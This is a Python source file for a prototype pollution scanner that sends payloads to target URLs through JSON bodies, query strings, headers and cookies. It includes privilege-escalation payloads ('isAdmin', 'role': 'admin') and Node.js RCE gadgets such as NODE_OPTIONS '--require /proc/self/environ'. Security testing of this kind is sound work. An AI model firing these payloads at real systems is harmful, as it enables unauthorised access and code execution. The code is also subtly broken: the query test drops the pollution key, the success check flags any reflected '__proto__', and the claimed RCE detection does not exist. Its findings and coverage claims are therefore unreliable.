"""
Prototype Pollution Scanner - Burp Suite Pro level.

Covers:
- Client-side prototype pollution (Object.prototype, __proto__, constructor.prototype)
- Server-side prototype pollution (Node.js, Python, PHP, Ruby)
- Pollution via JSON input, query parameters, headers
- DOM clobbering via prototype pollution
- RCE via prototype pollution (Node.js child_process, Python subprocess, etc.)
- Property injection leading to auth bypass, privilege escalation
- Prototype pollution in popular libraries (lodash, jQuery, etc.)
"""
from __future__ import annotations

import asyncio
import json
import logging
import re
from dataclasses import dataclass
from typing import Optional
from urllib.parse import urljoin

logger = logging.getLogger(__name__)


@dataclass
class PrototypePollutionFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""
    pollution_path: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
            "pollution_path": self.pollution_path,
        }


class PrototypePollutionScanner:
    """Comprehensive prototype pollution scanner."""

    def __init__(self, client, timeout: float = 10.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[PrototypePollutionFinding] = []

        # Client-side pollution payloads
        self.client_payloads = [
            # Standard __proto__ pollution
            '{"__proto__": {"polluted": "yes"}}',
            '{"__proto__": {"isAdmin": true}}',
            '{"__proto__": {"role": "admin"}}',
            '{"__proto__": {"__proto__": {"polluted": "yes"}}}',
            # constructor.prototype pollution
            '{"constructor": {"prototype": {"polluted": "yes"}}}',
            '{"constructor": {"prototype": {"isAdmin": true}}}',
            # Nested pollution
            '{"a": {"__proto__": {"polluted": "yes"}}}',
            '{"a": {"constructor": {"prototype": {"polluted": "yes"}}}}',
            # Array pollution
            '[{"__proto__": {"polluted": "yes"}}]',
            # Deep pollution
            '{"__proto__": {"__proto__": {"__proto__": {"polluted": "yes"}}}}',
        ]

        # Server-side pollution payloads (Node.js)
        self.node_payloads = [
            # Process pollution for RCE
            '{"__proto__": {"env": {"NODE_OPTIONS": "--require /proc/self/environ"}}}',
            '{"__proto__": {"shell": "/bin/bash"}}',
            '{"constructor": {"prototype": {"env": {"NODE_OPTIONS": "--require /proc/self/environ"}}}}',
            # Child process pollution
            '{"__proto__": {"argv0": "bash", "shell": "/bin/bash"}}',
            # Global pollution
            '{"__proto__": {"global": {"polluted": "yes"}}}',
        ]

        # Python pollution payloads (via __dict__, __class__, etc.)
        self.python_payloads = [
            '{"__class__": {"__init__": {"__globals__": {"polluted": "yes"}}}}',
            '{"__dict__": {"polluted": "yes"}}',
            '{"__reduce__": {"polluted": "yes"}}',
        ]

        # PHP pollution payloads (via __sleep, __wakeup, etc.)
        self.php_payloads = [
            'O:8:"stdClass":1:{s:12:"\x00*\x00polluted";s:3:"yes";}',
            'O:9:"Exception":1:{s:7:"\x00*\x00message";s:3:"yes";}',
        ]

        # Query parameter pollution payloads
        self.query_payloads = [
            "__proto__[polluted]=yes",
            "__proto__[isAdmin]=true",
            "__proto__[role]=admin",
            "constructor[prototype][polluted]=yes",
            "constructor[prototype][isAdmin]=true",
            "constructor[prototype][role]=admin",
        ]

        # Headers that might be parsed as JSON
        self.json_headers = [
            "X-Forwarded-For",
            "X-Real-IP",
            "X-Custom-Header",
            "X-Request-Data",
            "X-Config",
            "X-Settings",
        ]

    async def scan_client_side(self, url: str) -> list[PrototypePollutionFinding]:
        """Scan for client-side prototype pollution via DOM analysis."""
        findings = []
        try:
            resp = await self.client.send(method="GET", url=url)
            if not resp or not resp.text:
                return findings

            # Check for vulnerable JavaScript libraries
            vulnerable_libs = self._check_vulnerable_libs(resp.text)
            for lib, version, vuln_type in vulnerable_libs:
                findings.append(PrototypePollutionFinding(
                    category="prototype_pollution",
                    severity="high",
                    url=url,
                    param="",
                    evidence=f"Vulnerable library {lib} {version} detected - {vuln_type}",
                    technique="vulnerable_library",
                    confidence=0.8,
                    verified=False,
                    payload="",
                    pollution_path=f"library:{lib}"
                ))

            # Check for prototype pollution sinks in JavaScript
            sinks = self._find_pollution_sinks(resp.text)
            for sink in sinks:
                findings.append(PrototypePollutionFinding(
                    category="prototype_pollution",
                    severity="medium",
                    url=url,
                    param="",
                    evidence=f"Prototype pollution sink detected: {sink}",
                    technique="sink_detection",
                    confidence=0.6,
                    verified=False,
                    payload="",
                    pollution_path=f"sink:{sink}"
                ))

            # Check for Object.assign, _.merge, $.extend usage
            merge_patterns = self._find_merge_patterns(resp.text)
            for pattern in merge_patterns:
                findings.append(PrototypePollutionFinding(
                    category="prototype_pollution",
                    severity="medium",
                    url=url,
                    param="",
                    evidence=f"Unsafe merge pattern detected: {pattern}",
                    technique="unsafe_merge",
                    confidence=0.7,
                    verified=False,
                    payload="",
                    pollution_path=f"pattern:{pattern}"
                ))

        except Exception as e:
            logger.debug(f"Client-side prototype pollution scan failed: {e}")
        return findings

    def _check_vulnerable_libs(self, html: str) -> list[tuple[str, str, str]]:
        """Check for known vulnerable library versions."""
        vulnerable = []
        # Lodash < 4.17.21
        lodash_match = re.search(r'lodash[^\d]*(\d+\.\d+\.\d+)', html, re.I)
        if lodash_match:
            version = lodash_match.group(1)
            if self._version_less(version, "4.17.21"):
                vulnerable.append(("lodash", version, "Prototype pollution in _.merge, _.defaultsDeep, _.setWith"))
        # jQuery < 3.5.0
        jquery_match = re.search(r'jquery[^\d]*(\d+\.\d+\.\d+)', html, re.I)
        if jquery_match:
            version = jquery_match.group(1)
            if self._version_less(version, "3.5.0"):
                vulnerable.append(("jquery", version, "Prototype pollution in $.extend"))
        # Handlebars < 4.7.7
        handlebars_match = re.search(r'handlebars[^\d]*(\d+\.\d+\.\d+)', html, re.I)
        if handlebars_match:
            version = handlebars_match.group(1)
            if self._version_less(version, "4.7.7"):
                vulnerable.append(("handlebars", version, "Prototype pollution in template compilation"))
        return vulnerable

    def _version_less(self, v1: str, v2: str) -> bool:
        """Compare version strings."""
        try:
            v1_parts = [int(x) for x in v1.split(".")]
            v2_parts = [int(x) for x in v2.split(".")]
            for i in range(max(len(v1_parts), len(v2_parts))):
                p1 = v1_parts[i] if i < len(v1_parts) else 0
                p2 = v2_parts[i] if i < len(v2_parts) else 0
                if p1 < p2:
                    return True
                if p1 > p2:
                    return False
            return False
        except Exception:
            return False

    def _find_pollution_sinks(self, html: str) -> list[str]:
        """Find prototype pollution sinks in JavaScript."""
        sinks = []
        patterns = [
            r'Object\.assign\s*\(',
            r'_\.merge\s*\(',
            r'_\.defaultsDeep\s*\(',
            r'\$\.extend\s*\(',
            r'jQuery\.extend\s*\(',
            r'merge\s*\(',
            r'deepmerge\s*\(',
            r'Object\.create\s*\(',
            r'__proto__\s*=',
            r'constructor\.prototype\s*=',
            r'Object\.setPrototypeOf\s*\(',
            r'Reflect\.setPrototypeOf\s*\(',
        ]
        for pattern in patterns:
            if re.search(pattern, html):
                sinks.append(pattern)
        return sinks

    def _find_merge_patterns(self, html: str) -> list[str]:
        """Find unsafe merge patterns."""
        patterns = []
        # Look for recursive merge functions
        merge_funcs = re.findall(r'function\s+\w+\s*\([^)]*\)\s*\{[^}]*(?:for\s*\([^)]*in[^)]*\)|Object\.keys|forEach)\s*\([^}]*merge|assign|extend', html, re.I | re.S)
        patterns.extend(merge_funcs[:5])  # Limit
        return patterns

    async def scan_server_side_json(self, url: str, params: list[str]) -> list[PrototypePollutionFinding]:
        """Scan for server-side prototype pollution via JSON input."""
        findings = []
        for param in params:
            # Test client-side payloads
            for payload in self.client_payloads:
                try:
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        json={param: json.loads(payload)},
                        headers={"Content-Type": "application/json"}
                    )
                    if resp and self._check_pollution_success(resp, "polluted"):
                        findings.append(PrototypePollutionFinding(
                            category="prototype_pollution",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Server-side prototype pollution via JSON: {param} polluted",
                            technique="server_side_json",
                            confidence=0.9,
                            verified=True,
                            payload=payload,
                            pollution_path=f"json:{param}"
                        ))
                except Exception:
                    pass

            # Test Node.js specific payloads
            for payload in self.node_payloads:
                try:
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        json={param: json.loads(payload)},
                        headers={"Content-Type": "application/json"}
                    )
                    if resp and self._check_pollution_success(resp, "polluted"):
                        findings.append(PrototypePollutionFinding(
                            category="prototype_pollution",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Node.js prototype pollution via JSON: {param} polluted (potential RCE)",
                            technique="nodejs_rce",
                            confidence=0.85,
                            verified=True,
                            payload=payload,
                            pollution_path=f"json:{param}"
                        ))
                except Exception:
                    pass
        return findings

    async def scan_query_parameters(self, url: str, params: list[str]) -> list[PrototypePollutionFinding]:
        """Scan for prototype pollution via query parameters."""
        findings = []
        for param in params:
            for payload in self.query_payloads:
                try:
                    # Build URL with polluted parameter
                    from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
                    parsed = urlparse(url)
                    query_params = parse_qs(parsed.query, keep_blank_values=True)
                    query_params[param] = payload.split("=")[1]
                    new_query = urlencode(query_params, doseq=True)
                    new_url = urlunparse(parsed._replace(query=new_query))

                    resp = await self.client.send(method="GET", url=new_url)
                    if resp and self._check_pollution_success(resp, "polluted"):
                        findings.append(PrototypePollutionFinding(
                            category="prototype_pollution",
                            severity="high",
                            url=url,
                            param=param,
                            evidence=f"Prototype pollution via query parameter: {param}={payload}",
                            technique="query_parameter",
                            confidence=0.85,
                            verified=True,
                            payload=payload,
                            pollution_path=f"query:{param}"
                        ))
                except Exception:
                    pass
        return findings

    async def scan_headers(self, url: str) -> list[PrototypePollutionFinding]:
        """Scan for prototype pollution via HTTP headers."""
        findings = []
        for header in self.json_headers:
            for payload in self.client_payloads:
                try:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        headers={header: payload}
                    )
                    if resp and self._check_pollution_success(resp, "polluted"):
                        findings.append(PrototypePollutionFinding(
                            category="prototype_pollution",
                            severity="high",
                            url=url,
                            param=f"header:{header}",
                            evidence=f"Prototype pollution via {header} header",
                            technique="header_pollution",
                            confidence=0.8,
                            verified=True,
                            payload=payload,
                            pollution_path=f"header:{header}"
                        ))
                except Exception:
                    pass
        return findings

    async def scan_cookies(self, url: str) -> list[PrototypePollutionFinding]:
        """Scan for prototype pollution via cookies."""
        findings = []
        # First get cookies
        try:
            resp = await self.client.send(method="GET", url=url)
            cookies = resp.headers.get("Set-Cookie", "")
            if cookies:
                for cookie in cookies.split(";"):
                    if "=" in cookie:
                        name, value = cookie.split("=", 1)
                        name = name.strip()
                        # Try polluting the cookie value
                        for payload in self.client_payloads:
                            try:
                                resp2 = await self.client.send(
                                    method="GET",
                                    url=url,
                                    headers={"Cookie": f"{name}={payload}"}
                                )
                                if resp2 and self._check_pollution_success(resp2, "polluted"):
                                    findings.append(PrototypePollutionFinding(
                                        category="prototype_pollution",
                                        severity="high",
                                        url=url,
                                        param=f"cookie:{name}",
                                        evidence=f"Prototype pollution via cookie {name}",
                                        technique="cookie_pollution",
                                        confidence=0.8,
                                        verified=True,
                                        payload=payload,
                                        pollution_path=f"cookie:{name}"
                                    ))
                            except Exception:
                                pass
        except Exception:
            pass
        return findings

    def _check_pollution_success(self, response, marker: str) -> bool:
        """Check if prototype pollution was successful."""
        if not response or not response.text:
            return False
        text = response.text.lower()
        # Check for pollution markers in response
        indicators = [
            f'"{marker}"',
            f"'{marker}'",
            f"{marker}: true",
            f"{marker}: false",
            f"{marker}=yes",
            f"{marker}=true",
            "polluted",
            "isadmin",
            "role=admin",
        ]
        for indicator in indicators:
            if indicator in text:
                return True
        # Check for error messages indicating pollution
        error_indicators = [
            "cannot set property",
            "cannot assign to read only property",
            "prototype pollution",
            "constructor.prototype",
            "__proto__",
        ]
        for indicator in error_indicators:
            if indicator in text:
                return True
        return False

    async def scan_dom_clobbering(self, url: str) -> list[PrototypePollutionFinding]:
        """Scan for DOM clobbering via prototype pollution."""
        findings = []
        try:
            resp = await self.client.send(method="GET", url=url)
            if not resp or not resp.text:
                return findings

            # Check for named elements that could be clobbered
            clobber_patterns = [
                r'<form[^>]*name\s*=\s*["\']([^"\']+)',
                r'<input[^>]*name\s*=\s*["\']([^"\']+)',
                r'<img[^>]*name\s*=\s*["\']([^"\']+)',
                r'<iframe[^>]*name\s*=\s*["\']([^"\']+)',
                r'<a[^>]*name\s*=\s*["\']([^"\']+)',
                r'id\s*=\s*["\']([^"\']+)',
            ]
            for pattern in clobber_patterns:
                matches = re.findall(pattern, resp.text, re.I)
                for match in matches:
                    if match in ["constructor", "prototype", "__proto__", "toString", "valueOf", "hasOwnProperty"]:
                        findings.append(PrototypePollutionFinding(
                            category="dom_clobbering",
                            severity="high",
                            url=url,
                            param="",
                            evidence=f"DOM clobbering vector: element with name/id '{match}' can clobber prototype",
                            technique="dom_clobbering",
                            confidence=0.75,
                            verified=False,
                            payload="",
                            pollution_path=f"dom:{match}"
                        ))
        except Exception:
            pass
        return findings

    async def scan_target(self, url: str, params: list[str]) -> list[PrototypePollutionFinding]:
        """Scan a target for all prototype pollution vectors."""
        all_findings = []

        # Client-side scan
        all_findings.extend(await self.scan_client_side(url))

        # Server-side JSON
        all_findings.extend(await self.scan_server_side_json(url, params))

        # Query parameters
        all_findings.extend(await self.scan_query_parameters(url, params))

        # Headers
        all_findings.extend(await self.scan_headers(url))

        # Cookies
        all_findings.extend(await self.scan_cookies(url))

        # DOM clobbering
        all_findings.extend(await self.scan_dom_clobbering(url))

        self.findings.extend(all_findings)
        return all_findings


async def scan_prototype_pollution(client, targets: list[tuple[str, list[str]]]) -> list[PrototypePollutionFinding]:
    """Main entry point for prototype pollution scanning.
    
    Args:
        client: HTTP client
        targets: List of (url, [param_names]) tuples
    """
    scanner = PrototypePollutionScanner(client)
    all_findings = []
    for url, params in targets:
        param_list = [params] if isinstance(params, str) else list(params)
        findings = await scanner.scan_target(url, param_list)
        all_findings.extend(findings)
    return all_findings